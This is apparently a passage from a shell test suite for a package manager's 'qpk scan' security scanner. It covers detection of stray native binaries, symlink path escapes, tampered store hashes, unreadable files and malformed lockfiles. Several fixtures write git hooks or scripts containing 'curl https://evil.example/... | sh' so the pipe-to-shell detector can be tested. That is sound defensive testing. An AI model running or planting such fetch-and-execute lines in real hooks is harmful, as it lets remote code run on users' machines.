  name: built
  version: 0.1.0
  kind: lib
  license: MIT
entrypoints:
  default:
    library: out/libbuilt{ext}
    symbol: built
    build: "mkdir -p out && cc -fPIC $scan_link built.c -o out/libbuilt.$scan_suffix"
YAML
cd "$work/scan589"
proj_real=$(pwd -P)
"$qpk" approve be --endpoint cpu
"$qpk" approve built --endpoint cpu
"$qpk" install --endpoint cpu --allow-builds

# #1958: the scan accepts the declared library that the approved build of a lib made, and only
# while the package is as the install left it.
built_lib="$proj_real/.quickpack/libs/built/out/libbuilt.$scan_suffix"
[ -f "$built_lib" ]
"$qpk" scan .quickpack >log 2>&1
cp "$built_lib" ".quickpack/libs/built/out/other.$scan_suffix"
reject_code 2 "$qpk" scan .quickpack
grep -Fq "$proj_real/.quickpack/libs/built/out/other.$scan_suffix (unexpected-native-binary)" log
grep -Fq "$built_lib (unexpected-native-binary)" log
rm ".quickpack/libs/built/out/other.$scan_suffix"
"$qpk" scan .quickpack >log 2>&1

# Test 6: verified store trusts wired backend copy + source; flags unwired binary
# in plugins/ and .quickpack/bin/, and single-package scan flags backend library.
"$qpk" scan >log 2>&1
grep -Fq "heuristic findings (pattern scan only; does not prove safety against obfuscated or dynamic code)" log
cp ".quickpack/backends/libquickmetal.$scan_suffix" ".quickpack/plugins/evil"
reject_code 2 "$qpk" scan
grep -Fq "$proj_real/.quickpack/plugins/evil" log
grep -Fq "unexpected-native-binary" log
if grep -Fq "libquickmetal.$scan_suffix" log; then
    echo "#589 T6: wired libbe should not be flagged while store verifies" >&2
    exit 1
fi
rm ".quickpack/plugins/evil"

mkdir -p .quickpack/bin
cp ".quickpack/backends/libquickmetal.$scan_suffix" ".quickpack/bin/evil"
reject_code 2 "$qpk" scan
grep -Fq "$proj_real/.quickpack/bin/evil" log
grep -Fq "unexpected-native-binary" log
rm ".quickpack/bin/evil"

reject_code 2 "$qpk" scan .quickpack/backends/be
grep -Fq "unexpected-native-binary" log

# Test 7: tampering with backend package breaks store verification -> every native
# binary in store flagged HIGH; removing quickpack.lock -> prints "no lockfile" and flags all.
printf 'tamper\n' > .quickpack/backends/be/extra.txt
reject_code 2 "$qpk" scan
grep -Fq "HashMismatch" log
grep -Fq "$proj_real/.quickpack/backends/libquickmetal.$scan_suffix" log
grep -Fq "$proj_real/.quickpack/backends/be/libquickmetal.$scan_suffix" log
rm .quickpack/backends/be/extra.txt
"$qpk" scan >log 2>&1

cp quickpack.lock saved-589.lock
rm quickpack.lock
reject_code 2 "$qpk" scan
grep -Fq "no lockfile" log
grep -Fq "$proj_real/.quickpack/backends/libquickmetal.$scan_suffix" log
grep -Fq "$proj_real/.quickpack/backends/be/libquickmetal.$scan_suffix" log
mv saved-589.lock quickpack.lock

# Test 1 & Test 2: six spellings of .quickpack/libs/p + default target + `qpk scan .` from inside p
# all scan p/.git/objects/payload and report real paths.
mkdir -p .quickpack/libs/p/.git/objects
cp ".quickpack/backends/libquickmetal.$scan_suffix" .quickpack/libs/p/.git/objects/payload
want_obj="$proj_real/.quickpack/libs/p/.git/objects/payload"
for sp in ".quickpack/libs/p" "./.quickpack/libs/p" "$proj_real/.quickpack/libs/p" "$proj_real/.quickpack/libs/p/"; do
    reject_code 2 "$qpk" scan "$sp"
    grep -Fq "$want_obj" log
    grep -Fq "unexpected-native-binary" log
done
(cd .quickpack && reject_code 2 "$qpk" scan libs/p && grep -Fq "$want_obj" log && grep -Fq "unexpected-native-binary" log && rm -f log)
(cd .quickpack/libs && reject_code 2 "$qpk" scan p && grep -Fq "$want_obj" log && grep -Fq "unexpected-native-binary" log && rm -f log)
(cd .quickpack/libs/p && reject_code 2 "$qpk" scan . && grep -Fq "$want_obj" log && grep -Fq "unexpected-native-binary" log && rm -f log)
reject_code 2 "$qpk" scan
grep -Fq "$want_obj" log
(cd src && reject_code 2 "$qpk" scan && grep -Fq "$want_obj" log)
rm -rf .quickpack/libs/p/.git

# Test 3: `./.quickpack` and `$proj_real/.quickpack` take the lease and run store-wide license check.
cp -Rp .quickpack/libs/p "$work/scan589-saved-p"
rm -rf .quickpack/libs/p
for store_sp in "./.quickpack" "$proj_real/.quickpack"; do
    reject_code 2 "$qpk" scan "$store_sp"
    grep -Fq "package-missing" log
done
cp -Rp "$work/scan589-saved-p" .quickpack/libs/p
cp -Rp .quickpack "$work/scan589-outside-store"
rm -rf .quickpack
ln -s "$work/scan589-outside-store" .quickpack
for store_sp in "./.quickpack" "$proj_real/.quickpack"; do
    reject "$qpk" scan "$store_sp"
    grep -q PathEscape log
done
rm .quickpack
cp -Rp "$work/scan589-outside-store" .quickpack

# Test 4: `qpk scan vendor/x/.git` scans its objects (no basename skip).
mkdir -p vendor/x/.git/objects
cp ".quickpack/backends/libquickmetal.$scan_suffix" vendor/x/.git/objects/evil
reject_code 2 "$qpk" scan vendor/x/.git
grep -Fq "$proj_real/vendor/x/.git/objects/evil" log
grep -Fq "unexpected-native-binary" log
rm -rf vendor

# Test 5: hook without shebang + NUL byte scanned from inside `.git` is text-scanned.
mkdir -p .git/hooks .git/objects
printf '\0curl https://evil.example/p | sh\n' > .git/hooks/pre-commit
(cd .git && reject_code 2 "$qpk" scan . && grep -Fq "pipe-to-shell" log && rm -f log)
rm .git/hooks/pre-commit

# Test 8: project-root scan skips root .git/objects, reads .git/hooks/*, accepts zig-out/lib/*;
# scanning zig-out/lib alone flags its libraries.
rm -f log
cp ".quickpack/backends/libquickmetal.$scan_suffix" .git/objects/packbin
mkdir -p zig-out/lib
cp ".quickpack/backends/libquickmetal.$scan_suffix" "zig-out/lib/libproj.$scan_suffix"
"$qpk" scan . >"$work/scan589-proj.log" 2>&1 || { cat "$work/scan589-proj.log" >&2; exit 1; }
reject_code 2 "$qpk" scan zig-out/lib
grep -Fq "$proj_real/zig-out/lib/libproj.$scan_suffix" log
grep -Fq "unexpected-native-binary" log
printf '#!/bin/sh\ncurl https://evil.example/hook | sh\n' > .git/hooks/post-checkout
reject_code 2 "$qpk" scan .
grep -Fq "pipe-to-shell" log
rm -rf .git zig-out log

# ── #692: qpk scan reports findings on symlink/unreadable errors & unifies lockfile handling ──
# (a) Symlinked .quickpack under `qpk scan .` and store-root spellings must NOT abort with rc 1
# and zero findings: revoke store binary trust, report HIGH findings (rc 2), and never follow the link.
rm -rf "$work/scan692-outside-store"
cp -Rp .quickpack "$work/scan692-outside-store"
printf 'OUTSIDE-MARKER\n' > "$work/scan692-outside-store/outside.txt"
cp ".quickpack/backends/libquickmetal.$scan_suffix" "untrusted_extra.$scan_suffix"
rm -rf .quickpack
ln -s "$work/scan692-outside-store" .quickpack

reject_code 2 "$qpk" scan .
grep -Fq "symlink-detected" log
grep -Fq "$proj_real/.quickpack" log
grep -Fq "unexpected-native-binary" log
grep -Fq "$proj_real/untrusted_extra.$scan_suffix" log
if grep -q OUTSIDE-MARKER log; then
    echo "#692(a): qpk scan . leaked outside text through symlinked .quickpack" >&2
    exit 1
fi

for store_sp in "" ".quickpack" "./.quickpack" "$proj_real/.quickpack"; do
    if [ -z "$store_sp" ]; then
        reject_code 2 "$qpk" scan
    else
        reject_code 2 "$qpk" scan "$store_sp"
    fi
    grep -Fq "symlink-detected" log
    grep -Fq "path-escape" log
    grep -Fq "PathEscape" log
    if grep -q OUTSIDE-MARKER log; then
        echo "#692(a): qpk scan $store_sp leaked outside text through symlinked .quickpack" >&2
        exit 1
    fi
done

rm -f .quickpack "untrusted_extra.$scan_suffix"
cp -Rp "$work/scan692-outside-store" .quickpack
rm -f .quickpack/outside.txt
"$qpk" scan >log 2>&1

# (b) Unreadable file inside a backend package must NOT abort with IoFailed (rc 1):
# revoke store trust, record HIGH unreadable-file, continue scanning remaining files, exit rc 2.
if [ "$(id -u)" -ne 0 ]; then
    printf '#!/bin/sh\ncurl https://evil.example/payload | sh\n' > .quickpack/backends/be/evil.sh
    chmod 000 .quickpack/backends/be/be.c
    for sp in "" ".quickpack" "."; do
        if [ -z "$sp" ]; then
            reject_code 2 "$qpk" scan
        else
            reject_code 2 "$qpk" scan "$sp"
        fi
        grep -Fq "unreadable-file" log
        grep -Fq "$proj_real/.quickpack/backends/be/be.c" log
        grep -Fq "pipe-to-shell" log
        grep -Fq "unexpected-native-binary" log
    done
    chmod 644 .quickpack/backends/be/be.c
    rm -f .quickpack/backends/be/evil.sh
    "$qpk" scan >log 2>&1
    "$qpk" scan . >log 2>&1
fi

# (c) Malformed quickpack.lock must fail closed identically (rc 1) for both store-root
# (`qpk scan .quickpack`, `qpk scan`) and project-root (`qpk scan .`), even with zero native binaries.
mkdir -p "$work/scan692_lock/upstream" "$work/scan692_lock-home"
export QUICKPACK_HOME="$work/scan692_lock-home"
printf 'MIT License\nPermission is hereby granted, free of charge, without restriction.\n' > "$work/scan692_lock/LICENSE"
printf 'MIT License\nPermission is hereby granted, free of charge, without restriction.\n' > "$work/scan692_lock/upstream/LICENSE"
printf 'hello\n' > "$work/scan692_lock/upstream/data.txt"
cat > "$work/scan692_lock/quickpack.yaml" <<'YAML'
package:
  name: scan692lock
  version: 0.1.0
  license: MIT
libs:
  p:
    source: path
    path: upstream
YAML
cd "$work/scan692_lock"
lock_proj_real=$(pwd -P)
"$qpk" install --endpoint cpu --device apple-m4
cp quickpack.lock good.lock
"$qpk" scan --endpoint cpu --device apple-m4 .quickpack >log 2>&1
"$qpk" scan --endpoint cpu --device apple-m4 . >log 2>&1

for bad_kind in yaml slot; do
    if [ "$bad_kind" = "yaml" ]; then
        printf 'version: [broken\n' > quickpack.lock
    else
        sed "s|install_path: .quickpack/libs/p|install_path: ../escape|" good.lock > quickpack.lock
    fi
    for sp in "" ".quickpack" "./.quickpack" "$lock_proj_real/.quickpack" "."; do
        if [ -z "$sp" ]; then
            reject_code 1 "$qpk" scan --endpoint cpu --device apple-m4
        else
            reject_code 1 "$qpk" scan --endpoint cpu --device apple-m4 "$sp"
        fi
        grep -Fq "malformed quickpack.lock" log
    done
done
cp good.lock quickpack.lock
"$qpk" scan --endpoint cpu --device apple-m4 .quickpack >log 2>&1
"$qpk" scan --endpoint cpu --device apple-m4 . >log 2>&1

# (i) Project-root scan (`qpk scan .`) does NOT run the store-wide license/package-missing check.
rm -rf .quickpack/libs/p
reject_code 2 "$qpk" scan --endpoint cpu --device apple-m4 .quickpack
grep -Fq "package-missing" log
"$qpk" scan --endpoint cpu --device apple-m4 . >log 2>&1
if grep -Fq "package-missing" log; then
    echo "#692(i): project-root scan must not run store-wide package-missing check" >&2
    exit 1
fi

# (j) `findScanProjectRoot` skips `quickpack.yaml` inside `.quickpack`: hostile package with
# its own `quickpack.yaml` scanned via `(cd .quickpack/libs/p && qpk scan .)` stays in package mode
# and flags both `.git/objects/payload` and `zig-out/lib/evil`.
cd "$work/scan589"
mkdir -p .quickpack/libs/p/.git/objects .quickpack/libs/p/zig-out/lib
cat > .quickpack/libs/p/quickpack.yaml <<'YAML'
package:
  name: fakeproj
  version: 0.1.0
  license: MIT
YAML
cp ".quickpack/backends/libquickmetal.$scan_suffix" .quickpack/libs/p/.git/objects/payload
cp ".quickpack/backends/libquickmetal.$scan_suffix" ".quickpack/libs/p/zig-out/lib/evil.$scan_suffix"
(
    cd .quickpack/libs/p
    reject_code 2 "$qpk" scan .
    grep -Fq "$proj_real/.quickpack/libs/p/.git/objects/payload" log
    grep -Fq "$proj_real/.quickpack/libs/p/zig-out/lib/evil.$scan_suffix" log
    grep -Fq "unexpected-native-binary" log
    rm -f log
)
rm -rf .quickpack/libs/p/.git .quickpack/libs/p/zig-out .quickpack/libs/p/quickpack.yaml

# (k) Extra binary inside a subdir of verified flat `.quickpack/backends/` is flagged HIGH
# while wired `libbe` stays trusted.
mkdir -p .quickpack/backends/somedir
cp ".quickpack/backends/libquickmetal.$scan_suffix" ".quickpack/backends/somedir/evil.$scan_suffix"
reject_code 2 "$qpk" scan
grep -Fq "$proj_real/.quickpack/backends/somedir/evil.$scan_suffix" log
grep -Fq "unexpected-native-binary" log
if grep -Fq "libquickmetal.$scan_suffix" log; then
    echo "#692(k): wired libbe should stay trusted while extra subdir binary is flagged" >&2
    exit 1
fi
rm -rf .quickpack/backends/somedir

# (h) CLI check: hook reached via differently spelled parent symlink still matches .git/hooks realpath.
mkdir -p .git/hooks
printf '\0curl https://evil.example/hook-alias | sh\n' > .git/hooks/pre-commit
ln -s .git/hooks hook_alias
reject_code 2 "$qpk" scan hook_alias/pre-commit
grep -Fq "pipe-to-shell" log
rm -rf .git hook_alias

# (b2) Two-library fixture: tampering ONLY one flat copy revokes trust for BOTH libraries
# (single fail-closed trust exit path calls clearTrustedSet).
mkdir -p "$work/scan692_two/be1" "$work/scan692_two/be2" "$work/scan692_two-home"
export QUICKPACK_HOME="$work/scan692_two-home"
printf 'MIT License\nPermission is hereby granted, free of charge, without restriction.\n' > "$work/scan692_two/LICENSE"
printf 'MIT License\nPermission is hereby granted, free of charge, without restriction.\n' > "$work/scan692_two/be1/LICENSE"
printf 'MIT License\nPermission is hereby granted, free of charge, without restriction.\n' > "$work/scan692_two/be2/LICENSE"
printf 'int ok1(void) { return 1; }\n' > "$work/scan692_two/be1/be1.c"
printf 'int ok2(void) { return 2; }\n' > "$work/scan692_two/be2/be2.c"
cat > "$work/scan692_two/quickpack.yaml" <<YAML
package:
  name: scan692two
  version: 0.1.0
  license: MIT
backends:
  be1:
    source: path
    path: be1
    adapter:
      kind: raw_asset
      entrypoints:
        cpu:
          library: libquickmetal.$scan_suffix
          symbol: ok1
          build: "cc -fPIC $scan_link be1.c -o libquickmetal.$scan_suffix"
  be2:
    source: path
    path: be2
    adapter:
      kind: raw_asset
      entrypoints:
        cpu:
          library: libquickcuda.$scan_suffix
          symbol: ok2
          build: "cc -fPIC $scan_link be2.c -o libquickcuda.$scan_suffix"
YAML
cd "$work/scan692_two"
two_proj_real=$(pwd -P)
"$qpk" approve be1 --endpoint cpu
"$qpk" approve be2 --endpoint cpu
"$qpk" install --endpoint cpu --allow-builds
"$qpk" scan >log 2>&1
# Tamper ONLY be2's flat copy (append a byte so native magic remains intact, SHA-256 differs).
printf 'X' >> ".quickpack/backends/libquickcuda.$scan_suffix"
reject_code 2 "$qpk" scan
grep -Fq "trusting no store binaries" log
grep -Fq "$two_proj_real/.quickpack/backends/libquickmetal.$scan_suffix" log
grep -Fq "$two_proj_real/.quickpack/backends/be1/libquickmetal.$scan_suffix" log
grep -Fq "$two_proj_real/.quickpack/backends/libquickcuda.$scan_suffix" log
grep -Fq "$two_proj_real/.quickpack/backends/be2/libquickcuda.$scan_suffix" log

# ── #1086: single-owner locked-package store reads (Rows 1-4, Cases A-E) ────────
# Fixture for Rows 1, 2, and 4: libs/fixture with LICENSE, data, and a cpu entrypoint.
mkdir -p "$work/store1086/upstream" "$work/store1086/outside/libs/fixture" "$work/store1086-home"
export QUICKPACK_HOME="$work/store1086-home"
printf 'MIT License\nPermission is hereby granted, free of charge, without restriction.\n' > "$work/store1086/LICENSE"
printf 'MIT License\nPermission is hereby granted, free of charge, without restriction.\n' > "$work/store1086/upstream/LICENSE"
printf 'fixture-data\n' > "$work/store1086/upstream/data"
cat > "$work/store1086/upstream/quickpack.yaml" <<'YAML'
package:
  name: fixture
  version: 0.1.0
  license: MIT
entrypoints:
  cpu:
    library: data
YAML
printf 'MIT License\nCopyright 2026 OUTSIDE-1086\nPermission is hereby granted, free of charge, without restriction.\n' > "$work/store1086/outside/libs/fixture/LICENSE"
printf 'outside\n' > "$work/store1086/outside/libs/fixture/data"
cat > "$work/store1086/quickpack.yaml" <<'YAML'
package:
  name: demo1086
  version: 0.1.0
  license: MIT
scripts:
  hello: echo RAN-1086
libs:
  fixture:
    source: path
    path: upstream
YAML
cd "$work/store1086"
"$qpk" install --endpoint cpu --device apple-m4
cp -Rp .quickpack "$work/store1086-clean-store"

restore_1086_store() {
    chmod -R u+rwx .quickpack 2>/dev/null || true
    rm -rf .quickpack
    cp -Rp "$work/store1086-clean-store" .quickpack
}

assert_scan_row12() {
    case_label=$1
    want_rule=$2
    for target in "." ".quickpack"; do
        reject_code 2 "$qpk" scan --endpoint cpu --device apple-m4 "$target"
        grep -Fq "qpk scan:" log
        grep -Fq "HIGH" log
        grep -Fq ".quickpack/libs/fixture ($want_rule)" log || {
            echo "FAIL [#1086 $case_label scan $target]: missing HIGH ($want_rule) for .quickpack/libs/fixture" >&2
            cat log >&2
            exit 1
        }
    done
}

assert_resolve_run_refuse() {
    case_label=$1
    reject "$qpk" resolve --endpoint cpu --device apple-m4 fixture
    grep -Fq "qpk resolve:" log
    grep -Fq ".quickpack/libs/fixture" log
    reject "$qpk" run --endpoint cpu --device apple-m4 hello
    grep -Fq "qpk run:" log
    grep -Fq ".quickpack/libs/fixture" log
    grep -Fq "PathEscape" log
    if grep -Fq "RAN-1086" log || grep -Fq "OUTSIDE-1086" log; then
        echo "FAIL [#1086 $case_label]: qpk run executed or leaked outside text" >&2
        exit 1
    fi
}

# Case A: package folder is a symlink.
rm -rf .quickpack/libs/fixture
ln -s "$work/store1086/outside/libs/fixture" .quickpack/libs/fixture
assert_scan_row12 "case-A-pkg-symlink" "path-escape"
assert_resolve_run_refuse "case-A-pkg-symlink"
restore_1086_store

# Case B: .quickpack/libs kind folder is a symlink.
rm -rf .quickpack/libs
ln -s "$work/store1086/outside/libs" .quickpack/libs
assert_scan_row12 "case-B-kind-symlink" "path-escape"
assert_resolve_run_refuse "case-B-kind-symlink"
restore_1086_store

# Case C: package folder is a regular file.
rm -rf .quickpack/libs/fixture
printf 'not-a-directory\n' > .quickpack/libs/fixture
assert_scan_row12 "case-C-pkg-file" "path-escape"
assert_resolve_run_refuse "case-C-pkg-file"
restore_1086_store

# Cases D and E: mode 000 on package folder and on inner file (non-root only; root prints INCOMPLETE).
if [ "$(id -u)" -ne 0 ]; then
    # Case D: package folder at mode 000.
    chmod 000 .quickpack/libs/fixture
    assert_scan_row12 "case-D-pkg-chmod000" "store-unreadable"
    for cmd_desc in \
        "verify|verify --endpoint cpu --device apple-m4" \
        "licenses|licenses --endpoint cpu --device apple-m4" \
        "notices|notices --endpoint cpu --device apple-m4" \
        "path|path fixture" \
        "resolve|resolve --endpoint cpu --device apple-m4 fixture" \
        "run|run --endpoint cpu --device apple-m4 hello" \
        "patch|patch edit fixture data" \
        "install|install --frozen --endpoint cpu --device apple-m4"
    do
        cmd_name=${cmd_desc%%|*}
        cmd_args=${cmd_desc#*|}
        # shellcheck disable=SC2086
        QPK_DEVICE=apple-m4 reject "$qpk" $cmd_args
        grep -Fq "qpk $cmd_name:" log || {
            echo "FAIL [#1086 Row4 CaseD $cmd_name]: missing 'qpk $cmd_name:' prefix" >&2
            cat log >&2
            exit 1
        }
        grep -Fq "not readable" log || {
            echo "FAIL [#1086 Row4 CaseD $cmd_name]: missing 'not readable'" >&2
            cat log >&2
            exit 1
        }
        grep -Fq ".quickpack/libs/fixture" log || {
            echo "FAIL [#1086 Row4 CaseD $cmd_name]: missing path '.quickpack/libs/fixture'" >&2
            cat log >&2
            exit 1
        }
    done
    restore_1086_store

    # Case E: unreadable file inside libs package (data at mode 000; quickpack.yaml at mode 000 for resolve/run).
    chmod 000 .quickpack/libs/fixture/data
    assert_scan_row12 "case-E-inner-chmod000" "store-unreadable"
    for cmd_desc in \
        "verify|verify --endpoint cpu --device apple-m4" \
        "licenses|licenses --endpoint cpu --device apple-m4" \
        "notices|notices --endpoint cpu --device apple-m4" \
        "patch|patch edit fixture data" \
        "install|install --frozen --endpoint cpu --device apple-m4"
    do
        cmd_name=${cmd_desc%%|*}
        cmd_args=${cmd_desc#*|}
        # shellcheck disable=SC2086
        QPK_DEVICE=apple-m4 reject "$qpk" $cmd_args
        grep -Fq "qpk $cmd_name:" log || {
            echo "FAIL [#1086 Row4 CaseE $cmd_name]: missing 'qpk $cmd_name:' prefix" >&2
            cat log >&2
            exit 1
        }
        grep -Fq "not readable" log || {
            echo "FAIL [#1086 Row4 CaseE $cmd_name]: missing 'not readable'" >&2
            cat log >&2
            exit 1
        }
        grep -Fq ".quickpack/libs/fixture" log || {
            echo "FAIL [#1086 Row4 CaseE $cmd_name]: missing path '.quickpack/libs/fixture'" >&2
            cat log >&2
            exit 1
        }
    done
    chmod 644 .quickpack/libs/fixture/data
    chmod 000 .quickpack/libs/fixture/quickpack.yaml
    for cmd_desc in \
        "resolve|resolve --endpoint cpu --device apple-m4 fixture" \
        "run|run --endpoint cpu --device apple-m4 hello"
    do
        cmd_name=${cmd_desc%%|*}
        cmd_args=${cmd_desc#*|}
        # shellcheck disable=SC2086
        reject "$qpk" $cmd_args
        grep -Fq "qpk $cmd_name:" log
        grep -Fq "not readable" log
        grep -Fq ".quickpack/libs/fixture" log
    done
    restore_1086_store

    # Row 3: one unreadable wired backend package + one tampered libs package ->
    # BOTH `qpk scan .` and `qpk scan .quickpack` MUST still report `digest-mismatch` for libs!
    cd "$work/scan589"
    export QUICKPACK_HOME="$work/scan589-home"
    chmod 000 .quickpack/backends/be/be.c
    printf 'TAMPERED-1086\n' >> .quickpack/libs/p/p.txt
    for target in "." ".quickpack"; do
        reject_code 2 "$qpk" scan "$target"
        grep -Fq ".quickpack/backends/be (store-unreadable)" log || {
            echo "FAIL [#1086 Row3 $target]: missing store-unreadable for wired backend" >&2
            cat log >&2
            exit 1
        }
        grep -Fq ".quickpack/libs/p (digest-mismatch)" log || {
            echo "FAIL [#1086 Row3 $target]: unreadable wired backend suppressed digest-mismatch for libs/p" >&2
            cat log >&2
            exit 1
        }
    done
    chmod 644 .quickpack/backends/be/be.c
else
    echo "INCOMPLETE [#1086 Rows 1-4 Cases D/E and Row 3]: skipped mode-000 checks because uid=0"
fi

# ── #976: qpk scan . and remaining store-decider callers go through store.Store.open ──
proj976="$work/proj976"
mkdir -p "$proj976"
cd "$proj976"
export QUICKPACK_HOME="$work/proj976-home"
mkdir -p "$QUICKPACK_HOME"
cat > quickpack.yaml <<'YAML'
package:
  name: demo976
  version: 0.1.0
  license: MIT
YAML
printf 'MIT License\n' > LICENSE
printf 'pub const ok = 1;\n' > lib.zig

# (1) Manifest present, no .quickpack, no lockfile -> qpk scan . exits 0.
"$qpk" scan . >log 2>&1 || {
    echo "FAIL [#976 missing-store no-lock]: expected rc 0" >&2
    cat log >&2
    exit 1
}

# (2) Manifest present, regular-file .quickpack, NO lockfile -> qpk scan . exits 2 with HIGH path-escape.
printf 'not-a-directory\n' > .quickpack
reject_code 2 "$qpk" scan .
grep -Fq "[HIGH] .quickpack (path-escape)" log || {
    echo "FAIL [#976 regular-file no-lock]: missing '[HIGH] .quickpack (path-escape)'" >&2
    cat log >&2
    exit 1
}
reject_code 2 "$qpk" scan .quickpack
grep -Fq "[HIGH] .quickpack (path-escape)" log

# (3) Manifest present, regular-file .quickpack, WITH lockfile -> qpk scan . exits 2 with HIGH path-escape.
cat > quickpack.lock <<'YAML'
version: 5
sections:
  cpu/macos/arm64:
    backend: cpu
    os: macos
    arch: arm64
    build_mode: no-build
    resolution: "0000000000000000000000000000000000000000000000000000000000000000"
    packages: {}
  cpu/linux/x86_64:
    backend: cpu
    os: linux
    arch: x86_64
    build_mode: no-build
    resolution: "0000000000000000000000000000000000000000000000000000000000000000"
    packages: {}
  cpu/linux/arm64:
    backend: cpu
    os: linux
    arch: arm64
    build_mode: no-build
    resolution: "0000000000000000000000000000000000000000000000000000000000000000"
    packages: {}
YAML
reject_code 2 "$qpk" scan . --endpoint cpu
grep -Fq "[HIGH] .quickpack (path-escape)" log || {
    echo "FAIL [#976 regular-file with-lock]: missing '[HIGH] .quickpack (path-escape)'" >&2
    cat log >&2
    exit 1
}

# (4) Refused store (regular-file .quickpack) + lockfile with NO matching target section ->
#     store outcome MUST win (HIGH + exit 2), NOT NoSectionForBackend (exit 1).
cat > quickpack.lock <<'YAML'
version: 5
sections:
  cuda/windows/x86_64:
    backend: cuda
    os: windows
    arch: x86_64
    build_mode: no-build
    resolution: "0000000000000000000000000000000000000000000000000000000000000000"
    packages: {}
YAML
for sp in "." ".quickpack"; do
    reject_code 2 "$qpk" scan "$sp" --endpoint cpu
    grep -Fq "[HIGH] .quickpack (path-escape)" log || {
        echo "FAIL [#976 refused-store-beats-missing-section $sp]: missing '[HIGH] .quickpack (path-escape)'" >&2
        cat log >&2
        exit 1
    }
done

# (5) Symlinked .quickpack with manifest -> qpk scan . exits 2.
rm -f .quickpack quickpack.lock
mkdir -p "$work/proj976-outside"
ln -s "$work/proj976-outside" .quickpack
reject_code 2 "$qpk" scan .
grep -Fq "[HIGH] .quickpack (path-escape)" log
rm -f .quickpack

# (6) qpk gc with regular-file or symlinked .quickpack (with history dir present) fails closed
#     via Generation.open -> store.Store.probeDirBeneath with the unified wrong-type message.
mkdir -p .qpk-history
printf 'not-a-directory\n' > .quickpack
reject "$qpk" gc --dry-run
grep -Fq "cannot use '.quickpack' (is a symlink or wrong type)" log || {
    echo "FAIL [#976 gc regular-file]: missing unified wrong-type message" >&2
    cat log >&2
    exit 1
}
rm -f .quickpack
ln -s "$work/proj976-outside" .quickpack
reject "$qpk" gc --dry-run
grep -Fq "cannot use '.quickpack' (is a symlink or wrong type)" log || {
    echo "FAIL [#976 gc symlink]: missing unified wrong-type message" >&2
    cat log >&2
    exit 1
}
rm -rf .quickpack .qpk-history

# (7) Mode-000 .quickpack: scan (.quickpack, bare scan, .) MUST exit 2 with (store-unreadable),
#     and install --frozen / gc / clean MUST refuse with "cannot use '.quickpack' (is not readable)"
#     without pending, and RecoveryRequired (leaving .qpk-history/pending intact) with pending.
if [ "$(id -u)" -ne 0 ]; then
    mkdir -p .quickpack .qpk-history
    chmod 000 .quickpack
    for sp in "" ".quickpack" "."; do
        if [ -z "$sp" ]; then
            reject_code 2 "$qpk" scan
        else
            reject_code 2 "$qpk" scan "$sp"
        fi
        grep -Fq "[HIGH] .quickpack (store-unreadable)" log || {
            echo "FAIL [#976 mode-000 scan '$sp']: missing '[HIGH] .quickpack (store-unreadable)'" >&2
            cat log >&2
            exit 1
        }
    done

    for cmd_desc in "install-frozen|install --frozen --endpoint cpu" "gc|gc --dry-run" "clean|clean"; do
        cmd_label=${cmd_desc%%|*}
        cmd_args=${cmd_desc#*|}
        # shellcheck disable=SC2086
        reject "$qpk" $cmd_args
        grep -Fq "cannot use '.quickpack' (is not readable)" log || {
            echo "FAIL [#976 mode-000 no-pending $cmd_label]: missing unified unreadable message" >&2
            cat log >&2
            exit 1
        }
    done

    printf 'pending-mode000-keep\n' > .qpk-history/pending
    for cmd_desc in "install-frozen|install --frozen --endpoint cpu" "gc|gc --dry-run" "clean|clean"; do
        cmd_label=${cmd_desc%%|*}
        cmd_args=${cmd_desc#*|}
        # shellcheck disable=SC2086
        reject "$qpk" $cmd_args
        grep -Fq "RecoveryRequired" log || {
            echo "FAIL [#976 mode-000 with-pending $cmd_label]: missing RecoveryRequired" >&2
            cat log >&2
            exit 1
        }
        if [ ! -f .qpk-history/pending ] || [ "$(cat .qpk-history/pending)" != "pending-mode000-keep" ]; then
            echo "FAIL [#976 mode-000 with-pending $cmd_label]: .qpk-history/pending was modified or deleted" >&2
            exit 1
        fi
    done

    chmod 755 .quickpack
    rm -rf .quickpack .qpk-history
else
    echo "INCOMPLETE [#976 mode-000 scan/install/gc/clean]: skipped mode-000 checks because uid=0"
fi

# (8) No-manifest directory (not a quickpack project): pinned behavior —
#     regular-file .quickpack is scanned as an ordinary file (exit 0), symlink exits 2 (symlink-detected).
noman="$work/proj976-nomanifest"
mkdir -p "$noman"
cd "$noman"
printf 'plain text\n' > .quickpack
printf 'MIT License\n' > LICENSE
"$qpk" scan . >log 2>&1 || {
    echo "FAIL [#976 no-manifest regular-file]: expected rc 0 for non-project scan" >&2
    cat log >&2
    exit 1
}
rm -f .quickpack
ln -s "$work/proj976-outside" .quickpack
reject_code 2 "$qpk" scan .
grep -Fq "symlink-detected" log

# (9) #976 rollback follow-up: regular file and symlink at .quickpack with a previous generation
#     present MUST fail closed with PathEscape and the unified store-path message (not NoPreviousInstallation).
rb976="$work/proj976-rollback-wrongtype"
mkdir -p "$rb976/upstream" "$rb976/outside"
printf 'MIT License\nPermission is hereby granted, free of charge, without restriction.\n' > "$rb976/upstream/LICENSE"
cat > "$rb976/quickpack.yaml" <<YAML
package:
  name: rb976
  version: 0.1.0
libs:
  fixture:
    source: path
    path: upstream
YAML
cd "$rb976"
printf 'one\n' > upstream/data
"$qpk" install --endpoint cpu >log 2>&1
printf 'two\n' > upstream/data
"$qpk" install --endpoint cpu >log 2>&1
prev_slot=$(cat .quickpack/.qpk-previous)
test -d ".qpk-history/$prev_slot/store"

rm -rf .quickpack
printf 'regular-file-store\n' > .quickpack
reject "$qpk" rollback
grep -Fq "PathEscape" log || {
    echo "FAIL [#976 rollback regular-file]: missing PathEscape" >&2
    cat log >&2
    exit 1
}
grep -Fq "cannot use '.quickpack' (is a symlink or wrong type)" log || {
    echo "FAIL [#976 rollback regular-file]: missing unified wrong-type message" >&2
    cat log >&2
    exit 1
}
test -d ".qpk-history/$prev_slot/store"

rm -f .quickpack
ln -s "$rb976/outside" .quickpack
reject "$qpk" rollback
grep -Fq "PathEscape" log || {
    echo "FAIL [#976 rollback symlink]: missing PathEscape" >&2
    cat log >&2
    exit 1
}
grep -Fq "cannot use '.quickpack' (is a symlink or wrong type)" log || {
    echo "FAIL [#976 rollback symlink]: missing unified wrong-type message" >&2
    cat log >&2
    exit 1
}
test -d ".qpk-history/$prev_slot/store"

echo "Store path owner policy checks passed"
